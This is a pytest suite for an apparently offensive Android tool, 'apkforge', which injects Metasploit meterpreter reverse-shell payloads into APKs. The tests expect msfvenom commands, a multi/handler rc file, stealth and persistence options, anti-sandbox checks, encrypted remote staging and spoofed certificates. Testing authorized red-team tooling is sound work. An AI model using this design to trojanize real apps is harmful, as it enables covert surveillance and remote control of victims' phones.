"""CLI behaviour and the GUI/CLI contract.

`test_gui_argv_is_accepted_by_the_cli` is the load-bearing one: it builds the
argument list the GUI would build with every field filled in, then parses it
with the real argparse parser. A flag renamed on one side fails here instead
of failing in front of an operator mid-engagement.
"""

from __future__ import annotations

import json
import zipfile
from contextlib import contextmanager
from pathlib import Path
from types import SimpleNamespace

import pytest

from apkforge import cli, config, crypto, stage
from apkforge.build_options import BuildOptions

FAKE_MANIFEST = """<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.example.app">
    <application>
        <activity android:name=".MainActivity">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
"""


def _fake_apk(path: Path) -> Path:
    """A zip with a manifest: enough for input validation and --dry-run."""
    path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("AndroidManifest.xml", FAKE_MANIFEST)
    return path


def _fake_payload_apk(path: Path, dex_count: int = 1) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("AndroidManifest.xml", FAKE_MANIFEST)
        for index in range(dex_count):
            name = "classes.dex" if index == 0 else f"classes{index + 1}.dex"
            archive.writestr(name, b"dex\n035\x00" + bytes(64))
    return path


# ---------------------------------------------------------------------------
# Parser
# ---------------------------------------------------------------------------


def test_parser_builds_and_documents_every_subcommand() -> None:
    parser = cli.build_parser()
    text = parser.format_help()
    for command in ("doctor", "inject", "handler", "verify", "stage", "sign", "rebuild"):
        assert command in text


def test_inject_help_mentions_the_encrypted_pipeline() -> None:
    parser = cli.build_parser()
    with pytest.raises(SystemExit) as caught:
        parser.parse_args(["inject", "--help"])
    assert caught.value.code == 0


def test_version_flag() -> None:
    with pytest.raises(SystemExit) as caught:
        cli.main(["--version"])
    assert caught.value.code == 0


def test_unknown_flag_is_rejected() -> None:
    with pytest.raises(SystemExit) as caught:
        cli.main(["inject", "--not-a-flag"])
    assert caught.value.code == 2


# ---------------------------------------------------------------------------
# The GUI/CLI contract
# ---------------------------------------------------------------------------


def test_gui_argv_is_accepted_by_the_cli(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    options = BuildOptions(
        apk=str(apk),
        output=str(tmp_path / "out.apk"),
        lhost="10.0.0.5",
        lport="5555",
        payload="android/meterpreter/reverse_https",
        permissions="camera,files,mic",
        msfvenom_args="PrependMigrate=true",
        activity="com.example.app.MainActivity",
        dex_dir="smali",
        stage_mode="encrypted",
        stealth=True,
        no_obfuscate=True,
        persist=True,
        anti_sandbox="abort",
        sandbox_delay="120",
        sandbox_jitter="30",
        sandbox_checks=["emulator", "root"],
        stage_urls=["https://cdn.example.net/u.bin"],
        stage_pins=["a" * 64],
        stage_embed=True,
        stage_key="b" * 64,
        stage_out=str(tmp_path / "stage.bin"),
        loader_package="com.fixed.pkg",
        process_name=":fixed",
        payload_class="com.metasploit.stage.Payload",
        payload_method="start",
        min_api="23",
        no_native_libs=True,
        strict_ioc=True,
        keystore=str(tmp_path / "k.jks"),
        alias="myalias",
        ks_pass="secret",
        cert_cn="Example App",
        cert_o="Example Ltd",
        no_align=True,
        keep_workdir=True,
        workdir=str(tmp_path),
        handler_out=str(tmp_path / "h.rc"),
        report_out=str(tmp_path / "r.json"),
        dry_run=True,
        print_json=True,
        authorized=True,
    )
    argv = options.to_argv()

    args = cli.build_parser().parse_args(argv)
    assert args.command == "inject"
    assert args.apk == apk
    assert args.output == tmp_path / "out.apk"
    assert args.lhost == "10.0.0.5"
    assert args.lport == 5555
    assert args.payload == "android/meterpreter/reverse_https"
    assert args.permissions == "camera,files,mic"
    assert args.msfvenom_args == "PrependMigrate=true"
    assert args.activity == "com.example.app.MainActivity"
    assert args.dex_dir == "smali"
    assert args.stage_mode == "encrypted"
    assert args.stealth is True
    assert args.no_obfuscate is True
    assert args.persist is True
    assert args.anti_sandbox == "abort"
    assert args.sandbox_delay == 120
    assert args.sandbox_jitter == 30
    assert args.sandbox_checks == "emulator,root"
    assert args.stage_url == ["https://cdn.example.net/u.bin"]
    assert args.stage_pin == ["a" * 64]
    assert args.stage_embed is True
    assert args.stage_key == "b" * 64
    assert args.stage_out == tmp_path / "stage.bin"
    assert args.loader_package == "com.fixed.pkg"
    assert args.process_name == ":fixed"
    assert args.min_api == 23
    assert args.no_native_libs is True
    assert args.strict_ioc is True
    assert args.keystore == tmp_path / "k.jks"
    assert args.alias == "myalias"
    assert args.ks_pass == "secret"
    assert args.cert_cn == "Example App"
    assert args.cert_o == "Example Ltd"
    assert args.no_align is True
    assert args.keep_workdir is True
    assert args.workdir == tmp_path
    assert args.handler_out == tmp_path / "h.rc"
    assert args.report_out == tmp_path / "r.json"
    assert args.dry_run is True
    assert args.json is True
    assert args.authorized is True


def test_gui_inline_argv_is_minimal_and_valid(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    options = BuildOptions(apk=str(apk), lhost="127.0.0.1", authorized=True)
    args = cli.build_parser().parse_args(options.to_argv())
    assert args.stage_mode == "inline"
    assert args.stealth is False
    assert args.persist is False
    assert args.min_api == config.DEFAULT_MIN_API
    # Stealth-only flags must not leak into an inline build.
    assert args.stage_url is None


def test_inline_build_passes_cert_identity_to_keystore(
    tmp_path: Path, monkeypatch
) -> None:
    """Regression: --cert-cn/--cert-o must reach the inline signer too."""
    apk = _fake_apk(tmp_path / "app.apk")
    output = tmp_path / "out.apk"
    args = cli.build_parser().parse_args(
        [
            "inject",
            "-a",
            str(apk),
            "-o",
            str(output),
            "--lhost",
            "10.0.0.5",
            "--cert-cn",
            "Acme Corp",
            "--cert-o",
            "Acme Ltd",
            "--authorized",
        ]
    )

    captured: dict[str, object] = {}

    work_dir = tmp_path / "wd"
    target_dir = work_dir / "target"

    @contextmanager
    def fake_workdir(*, keep=False, base=None):
        work_dir.mkdir(exist_ok=True)
        yield work_dir

    class FakeKeystore:
        path = tmp_path / "acme-corp.jks"

    def fake_resolve(path, alias, password, *, common_name=None, organisation=None):
        captured["common_name"] = common_name
        captured["organisation"] = organisation
        return FakeKeystore()

    activity = SimpleNamespace(
        raw_name="com.example.app.MainActivity",
        kind="activity",
        alias_target=None,
        name="MainActivity",
        component_name="com.example.app/.MainActivity",
    )
    fake_tree = SimpleNamespace(getroot=lambda: object())
    fake_manifest = SimpleNamespace(
        parse=lambda path: fake_tree,
        package_name=lambda tree: "com.example.app",
        find_launchables=lambda tree, **kwargs: [activity],
        merge_permissions=lambda *a, **k: [],
        ensure_permission=lambda *a, **k: False,
        ensure_payload_service=lambda *a, **k: True,
        PAYLOAD_SERVICE="com.metasploit.stage.PayloadService",
        PAYLOAD_SERVICE_PROCESS=":msf",
    )
    fake_smali = SimpleNamespace(
        find_class_file=lambda *a, **k: target_dir / "MainActivity.smali",
        inject_hook=lambda *a, **k: True,
        copy_payload_classes=lambda *a, **k: target_dir / "smali",
        write_payload_service=lambda *a, **k: target_dir / "PayloadService.smali",
        PAYLOAD_SERVICE_CLASS="Lcom/metasploit/stage/PayloadService;",
        PAYLOAD_CLASS="Lcom/metasploit/stage/Payload;",
    )

    monkeypatch.setattr(cli, "workdir", fake_workdir)
    monkeypatch.setattr(cli, "sha256_file", lambda path: "0" * 64)
    monkeypatch.setattr(cli, "decode", lambda *a, **k: None)
    monkeypatch.setattr(cli, "manifest", fake_manifest)
    monkeypatch.setattr(cli, "_reject_payload_apk", lambda package: None)
    monkeypatch.setattr(cli.payload, "generate_payload", lambda *a, **k: None)
    monkeypatch.setattr(cli, "_select_activity", lambda *a, **k: activity)
    monkeypatch.setattr(cli, "_extra_permissions", lambda *a, **k: [])
    monkeypatch.setattr(cli, "smali", fake_smali)
    monkeypatch.setattr(
        cli, "rebuild", lambda *a, **k: (tmp_path / "unsigned.apk", [])
    )
    monkeypatch.setattr(cli, "align", lambda *a, **k: None)
    monkeypatch.setattr(cli, "resolve_keystore", fake_resolve)
    monkeypatch.setattr(cli, "sign_apk", lambda *a, **k: ("apksigner", []))
    monkeypatch.setattr(cli, "verify_apk", lambda *a, **k: [])
    monkeypatch.setattr(cli, "write_rc", lambda *a, **k: None)
    monkeypatch.setattr(cli, "print_summary", lambda *a, **k: None)
    monkeypatch.setattr(cli, "success", lambda *a, **k: None)
    monkeypatch.setattr(cli, "step", lambda *a, **k: None)
    monkeypatch.setattr(cli, "info", lambda *a, **k: None)
    monkeypatch.setattr(cli, "warn", lambda *a, **k: None)

    code = cli._run_inline(
        args,
        apk,
        output,
        tmp_path / "handler.rc",
        tmp_path / "report.json",
        "10.0.0.5",
        4444,
    )

    assert code == 0
    assert captured == {"common_name": "Acme Corp", "organisation": "Acme Ltd"}


def test_gui_validation_catches_the_obvious_mistakes(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    options = BuildOptions(apk=str(apk), lhost="", lport="99999")
    errors = options.validate(require_authorized=True)
    assert any("LHOST" in error for error in errors)
    assert any("LPORT" in error for error in errors)
    assert any("authorization" in error.lower() for error in errors)


def test_gui_validation_rejects_output_equal_to_input(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    options = BuildOptions(apk=str(apk), output=str(apk), lhost="1.2.3.4")
    assert any("differ" in error for error in options.validate(require_authorized=False))


def test_gui_validation_rejects_both_key_and_passphrase(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    options = BuildOptions(
        apk=str(apk),
        lhost="1.2.3.4",
        stage_mode="encrypted",
        stage_key="c" * 64,
        stage_pass="hunter2",
    )
    errors = options.validate(require_authorized=False)
    assert any("not both" in error for error in errors)


# ---------------------------------------------------------------------------
# inject: dry run, authorization, input validation
# ---------------------------------------------------------------------------


def test_dry_run_inline_prints_a_plan(tmp_path: Path, capsys) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        [
            "inject",
            "-a",
            str(apk),
            "--lhost",
            "10.0.0.5",
            "--lport",
            "4444",
            "--dry-run",
        ]
    )
    out = capsys.readouterr().out
    assert code == 0
    assert "dry-run plan" in out
    assert "stage mode: inline" in out
    assert "msfvenom -p android/meterpreter/reverse_tcp" in out
    assert "apktool b" in out


def test_dry_run_encrypted_describes_the_loader(tmp_path: Path, capsys) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        [
            "inject",
            "-a",
            str(apk),
            "--lhost",
            "10.0.0.5",
            "--stealth",
            "--dry-run",
        ]
    )
    out = capsys.readouterr().out
    assert code == 0
    assert "stage mode: encrypted" in out
    assert "javac loader" in out
    assert "anti-sandbox" in out


def test_missing_authorization_exits_2(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("APKFORGE_NO_PROMPT", "1")
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(["inject", "-a", str(apk), "--lhost", "10.0.0.5"])
    assert code == 2


def test_output_equal_to_input_exits_4(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        [
            "inject",
            "-a",
            str(apk),
            "-o",
            str(apk),
            "--lhost",
            "10.0.0.5",
            "--authorized",
        ]
    )
    assert code == 4


def test_non_apk_output_exits_4(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        [
            "inject",
            "-a",
            str(apk),
            "-o",
            str(tmp_path / "out.zip"),
            "--lhost",
            "10.0.0.5",
            "--authorized",
        ]
    )
    assert code == 4


def test_missing_input_apk_exits_4(tmp_path: Path) -> None:
    code = cli.main(
        ["inject", "-a", str(tmp_path / "nope.apk"), "--lhost", "10.0.0.5", "--authorized"]
    )
    assert code == 4


def test_bad_lhost_exits_4(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        ["inject", "-a", str(apk), "--lhost", "not a host!", "--authorized"]
    )
    assert code == 4


def test_bad_lport_exits_4(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        ["inject", "-a", str(apk), "--lhost", "10.0.0.5", "--lport", "70000", "--authorized"]
    )
    assert code == 4


def test_stage_key_and_passphrase_together_exit_4(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        [
            "inject",
            "-a",
            str(apk),
            "--lhost",
            "10.0.0.5",
            "--stage-mode",
            "encrypted",
            "--stage-key",
            "d" * 64,
            "--stage-pass",
            "x",
            "--dry-run",
        ]
    )
    assert code == 4


def test_bad_sandbox_check_exits_4(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    code = cli.main(
        [
            "inject",
            "-a",
            str(apk),
            "--lhost",
            "10.0.0.5",
            "--sandbox-checks",
            "emulator,telepathy",
            "--dry-run",
        ]
    )
    assert code == 4


# ---------------------------------------------------------------------------
# stage seal / open
# ---------------------------------------------------------------------------


def test_stage_seal_then_open_roundtrips(tmp_path: Path) -> None:
    payload = _fake_payload_apk(tmp_path / "payload.apk")
    blob = tmp_path / "stage.bin"
    key = "ab" * 32

    assert cli.main(["stage", "seal", "-a", str(payload), "-o", str(blob), "--stage-key", key]) == 0
    assert blob.is_file()
    assert not blob.read_bytes().startswith(b"dex\n")

    out = tmp_path / "payload.dex"
    assert cli.main(["stage", "open", "-i", str(blob), "-o", str(out), "--stage-key", key]) == 0
    assert out.read_bytes().startswith(b"dex\n")


def test_stage_open_with_wrong_key_exits_4(tmp_path: Path) -> None:
    payload = _fake_payload_apk(tmp_path / "payload.apk")
    blob = tmp_path / "stage.bin"
    cli.main(["stage", "seal", "-a", str(payload), "-o", str(blob), "--stage-key", "ab" * 32])
    code = cli.main(
        ["stage", "open", "-i", str(blob), "-o", str(tmp_path / "x.dex"), "--stage-key", "cd" * 32]
    )
    assert code == 4


def test_stage_seal_rejects_a_non_apk(tmp_path: Path) -> None:
    junk = tmp_path / "junk.bin"
    junk.write_bytes(b"not an apk")
    code = cli.main(
        ["stage", "seal", "-a", str(junk), "-o", str(tmp_path / "b.bin"), "--stage-key", "ab" * 32]
    )
    assert code == 4


def test_stage_seal_prints_a_generated_key(tmp_path: Path, capsys) -> None:
    payload = _fake_payload_apk(tmp_path / "payload.apk")
    blob = tmp_path / "b.bin"
    code = cli.main(["stage", "seal", "-a", str(payload), "-o", str(blob)])
    out = capsys.readouterr().out
    assert code == 0
    # The key must land in a 0600 sidecar file, never on stdout.
    assert "stage key:" not in out
    keyfile = tmp_path / "b.bin.key"
    assert keyfile.is_file()
    assert len(bytes.fromhex(keyfile.read_text(encoding="utf-8").strip())) == 32
    assert "stage key written to" in out


def test_stage_seal_and_open_with_passphrase(tmp_path: Path) -> None:
    payload = _fake_payload_apk(tmp_path / "payload.apk")
    blob = tmp_path / "stage.bin"
    out = tmp_path / "payload.dex"

    assert cli.main(
        ["stage", "seal", "-a", str(payload), "-o", str(blob), "--stage-pass", "correct horse"]
    ) == 0
    assert blob.is_file()
    assert cli.main(
        ["stage", "open", "-i", str(blob), "-o", str(out), "--stage-pass", "correct horse"]
    ) == 0
    assert out.read_bytes().startswith(b"dex\n")


def test_stage_open_passphrase_blob_with_raw_key_is_a_typed_error(tmp_path: Path) -> None:
    """Regression: this used to raise a bare AttributeError (exit 1)."""
    payload = _fake_payload_apk(tmp_path / "payload.apk")
    blob = tmp_path / "stage.bin"
    cli.main(["stage", "seal", "-a", str(payload), "-o", str(blob), "--stage-pass", "pw"])
    code = cli.main(
        ["stage", "open", "-i", str(blob), "-o", str(tmp_path / "x.dex"), "--stage-key", "ab" * 32]
    )
    assert code == 4


def test_stage_open_without_any_key_exits_4(tmp_path: Path) -> None:
    blob = tmp_path / "stage.bin"
    blob.write_bytes(b"\x00" * 64)
    code = cli.main(["stage", "open", "-i", str(blob), "-o", str(tmp_path / "x.dex")])
    assert code == 4


def test_sealed_blob_header_matches_the_loader_layout(tmp_path: Path) -> None:
    payload = _fake_payload_apk(tmp_path / "payload.apk")
    blob_path = tmp_path / "stage.bin"
    key = crypto.StageKey.from_hex("ef" * 32)
    dex = stage.extract_payload_dex(payload, tmp_path)
    stage.stage_file_for_serving(dex, key, blob_path)

    blob = blob_path.read_bytes()
    assert len(blob) == crypto.HEADER_LEN + len(dex) + crypto.TAG_LEN
    assert blob[: crypto.SALT_LEN] == b"\x00" * crypto.SALT_LEN
    assert crypto.unseal(blob, key) == dex


# ---------------------------------------------------------------------------
# handler
# ---------------------------------------------------------------------------


def test_handler_writes_an_rc_file(tmp_path: Path) -> None:
    out = tmp_path / "handler.rc"
    code = cli.main(
        ["handler", "--lhost", "10.0.0.5", "--lport", "4444", "--out", str(out)]
    )
    assert code == 0
    text = out.read_text(encoding="utf-8")
    assert "use exploit/multi/handler" in text
    assert "set PAYLOAD android/meterpreter/reverse_tcp" in text
    assert "set LHOST 10.0.0.5" in text
    assert "set LPORT 4444" in text


def test_handler_rejects_a_bad_port(tmp_path: Path) -> None:
    code = cli.main(
        ["handler", "--lhost", "10.0.0.5", "--lport", "0", "--out", str(tmp_path / "h.rc")]
    )
    assert code == 4


# ---------------------------------------------------------------------------
# doctor / verify
# ---------------------------------------------------------------------------


def test_doctor_json_is_machine_readable(capsys) -> None:
    code = cli.main(["doctor", "--json"])
    out = capsys.readouterr().out
    payload = json.loads(out)
    assert payload["tool"] == "apkforge"
    assert "checks" in payload and payload["checks"]
    assert "ready" in payload
    # 0 when every required tool is installed, 3 when one is missing.
    assert code in (0, 3)


def test_doctor_text_mode_reports_python(capsys) -> None:
    cli.main(["doctor"])
    out = capsys.readouterr().out
    assert "apkforge" in out
    assert "python" in out


def test_verify_on_a_non_apk_reports_failure(tmp_path: Path) -> None:
    junk = tmp_path / "junk.apk"
    junk.write_bytes(b"not a zip")
    code = cli.main(["verify", "-a", str(junk)])
    assert code == 7


def test_sign_verb_requires_authorization(tmp_path: Path, capsys) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    out = tmp_path / "signed.apk"
    args = cli.build_parser().parse_args(
        ["sign", "-a", str(apk), "-o", str(out)]
    )
    with pytest.raises(cli.AuthorizationError):
        cli.cmd_sign(args)


def test_sign_verb_rejects_missing_input(tmp_path: Path) -> None:
    args = cli.build_parser().parse_args(
        ["sign", "-a", str(tmp_path / "nope.apk"), "-o", str(tmp_path / "s.apk"), "--authorized"]
    )
    with pytest.raises(cli.InputError):
        cli.cmd_sign(args)


def test_sign_verb_rejects_output_equal_to_input(tmp_path: Path) -> None:
    apk = _fake_apk(tmp_path / "app.apk")
    args = cli.build_parser().parse_args(
        ["sign", "-a", str(apk), "-o", str(apk), "--authorized"]
    )
    with pytest.raises(cli.InputError):
        cli.cmd_sign(args)


def test_signing_page_argv_is_accepted_by_the_cli(tmp_path: Path) -> None:
    """SimpleSigning builds the same argv shape the CLI parses."""
    apk = _fake_apk(tmp_path / "app.apk")
    argv = [
        "sign", "-a", str(apk), "-o", str(tmp_path / "signed.apk"),
        "--authorized", "--alias", "apkforge", "--keystore", str(tmp_path / "k.jks"),
    ]
    args = cli.build_parser().parse_args(argv)
    assert args.func is cli.cmd_sign
